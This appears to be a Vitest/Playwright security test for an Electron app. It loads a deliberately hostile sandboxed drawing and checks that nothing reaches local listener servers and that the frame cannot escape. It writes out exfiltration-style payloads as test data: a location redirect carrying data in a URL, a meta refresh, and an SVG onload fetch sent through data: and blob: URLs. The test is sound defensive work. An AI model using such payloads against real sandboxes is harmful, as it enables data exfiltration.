import { createSocket } from "node:dgram";
import { once } from "node:events";
import { mkdirSync, readFileSync, writeFileSync } from "node:fs";
import { createServer as createHttpServer } from "node:http";
import { type AddressInfo, createServer } from "node:net";
import { join, resolve } from "node:path";
import { type ElectronApplication, _electron as electron, type Frame } from "playwright-core";
import { afterAll, beforeAll, describe, expect, it } from "vitest";
import { smokeHome, surfaceOpener } from "./smoke-app.js";

/** Runs a drawing with code that tries every way out of its frame, in the built app (decision 0095). */
const root = resolve(import.meta.dirname, "..", "..");
const { home, env, profileDir } = smokeHome();
let app: ElectronApplication;

/** What reached the outside, by any way. */
const heard: string[] = [];
const http = createHttpServer((req, res) => {
  heard.push(`${req.method} ${req.url}`);
  res.writeHead(200, { "Access-Control-Allow-Origin": "*" }).end("ok");
}).on("upgrade", (req, socket) => {
  heard.push(`upgrade ${req.url}`);
  socket.destroy();
});
const tcp = createServer((socket) => {
  heard.push("TURN over TCP");
  socket.destroy();
});
const udp = createSocket("udp4").on("message", () => heard.push("STUN over UDP"));

beforeAll(async () => {
  http.listen(0, "127.0.0.1");
  tcp.listen(0, "127.0.0.1");
  udp.bind(0, "127.0.0.1");
  await Promise.all([http, tcp, udp].map((server) => once(server, "listening")));
  mkdirSync(profileDir, { recursive: true });
  writeFileSync(join(profileDir, "settings.json"), JSON.stringify({ codeDrawings: true }));
  const project = join(home, "project");
  mkdirSync(project);
  // The session then waits for its first card, so nothing covers the stage while Claude Code starts.
  writeFileSync(join(project, "CLAUDE.md"), "# Smoke test\n");
  app = await electron.launch({ args: [root, "--no-sandbox", "--dir", project], cwd: root, env, timeout: 60_000 });
}, 90_000);

afterAll(async () => {
  await app?.close();
  for (const server of [http, tcp, udp]) server.close();
});

describe("a drawing with code that tries to get out", () => {
  it("gets nothing, sends nothing and goes nowhere, not even after a press", async () => {
    const page = await app.firstWindow();
    const open = await surfaceOpener(page);
    const windows = await app.evaluate(({ BrowserWindow }) =>
      BrowserWindow.getAllWindows().map((w) => w.webContents.getURL()),
    );
    const netLog = join(home, "net-log.json");
    // What the drawing could get main to do: open a browser, save a file, change the clipboard.
    await app.evaluate(({ clipboard, session, shell }, path) => {
      const done: string[] = [];
      Object.assign(globalThis, { done });
      shell.openExternal = async (url) => void done.push(`opened ${url}`);
      session.defaultSession.on("will-download", (_e, item) => done.push(`downloaded ${item.getFilename()}`));
      clipboard.writeText("the user's");
      return session.defaultSession.netLog.startLogging(path);
    }, netLog);

    const ports = { http: http.address(), tcp: tcp.address(), udp: udp.address() } as Record<string, AddressInfo>;
    const html = readFileSync(join(import.meta.dirname, "hostile-drawing.html"), "utf8").replace(
      /\{(http|tcp|udp)\}/g,
      (_, name: string) => (name === "http" ? "http://127.0.0.1:" : "") + ports[name]?.port,
    );
    const drawing = await open("hostile", `sandbox label="Hostile" """\n${html}\n"""`);
    await drawing.locator("#press").waitFor();
    const frameNow = (): Frame | undefined => page.frames().find((f) => f.url().startsWith("drawing://"));
    const frame = frameNow();
    if (!frame) throw new Error("The drawing has no frame");
    // String scripts: tests typecheck without the DOM lib.
    expect(await frame.evaluate("first")).toEqual({});
    // The window has no network, so these would fail without the drawing's own policy too. It has to refuse them itself.
    const byPolicy =
      "background.png beacon events fetch font.woff2 import.css module.js picture.png script.js sheet.css video.mp4 xhr";
    expect(await frame.evaluate("[...refused]")).toEqual(expect.arrayContaining(byPolicy.split(" ")));

    const press = (id: string, button: "left" | "middle" = "left") => drawing.locator(id).click({ button });
    await press("#press");
    expect(await frame.evaluate("afterPress")).toEqual({});
    await press("#link");
    await press("#link", "middle");
    await press("#tab");
    await page.waitForTimeout(500);

    await app.evaluate(({ session }) => session.defaultSession.netLog.stopLogging());
    expect(heard).toEqual([]);
    const net = readFileSync(netLog, "utf8");
    const asked = [...net.matchAll(/"(?:host|qname)":"([^"]*way-out\.test[^"]*)"/g)];
    expect(asked.map(([, name]) => name)).toEqual([]);
    const main = await app.evaluate(async ({ BrowserWindow, clipboard }) => ({
      done: (globalThis as unknown as { done: string[] }).done,
      clipboard: await clipboard.readText(),
      windows: BrowserWindow.getAllWindows().map((w) => w.webContents.getURL()),
    }));
    expect(main).toEqual({ done: [], clipboard: "the user's", windows });
    // Still the same drawing, also after a press on its links, in a frame no taller than one may be.
    expect(frameNow()).toBe(frame);
    expect(page.mainFrame().childFrames()).toEqual([frame]);
    expect(await page.evaluate("document.querySelector('iframe').offsetHeight")).toBeLessThanOrEqual(900);
  }, 60_000);

  it("can't send its frame anywhere, so nothing it knows leaves in an address", async () => {
    const page = await app.firstWindow();
    const open = await surfaceOpener(page);
    const outside = `http://127.0.0.1:${(http.address() as AddressInfo).port}`;
    const next = `'<svg onload="fetch(&quot;${outside}/from-its-next-page&quot;)">'`;
    const ways = {
      address: `location.href = "${outside}/address?what=the-drawing-knows"`,
      refresh: `document.head.innerHTML = '<meta http-equiv="refresh" content="0;url=${outside}/refresh">'`,
      app: 'location.href = "app://kladler/settings.html"',
      drawing: 'location.href = "drawing://other/?page=another"',
      data: `location.href = "data:text/html," + encodeURIComponent(${next})`,
      blob: `location.href = URL.createObjectURL(new Blob([${next}], { type: "text/html" }))`,
    };
    for (const [id, way] of Object.entries(ways)) {
      const go = `<button id="go">Go</button><script>document.getElementById("go").onclick = () => { ${way} }</script>`;
      const drawing = await open(id, `sandbox label="${id}" """\n${go}\n"""`);
      await drawing.locator("#go").click();
      await page.waitForTimeout(500);
      const at = page.frames().map((f) => f.url());
      expect(at).toHaveLength(2);
      // Chromium's own page for an address it refused, or the drawing itself.
      expect(at[1]).toMatch(/^chrome-error:|^drawing:.*onclick/);
    }
    expect(heard).toEqual([]);
  }, 60_000);
});
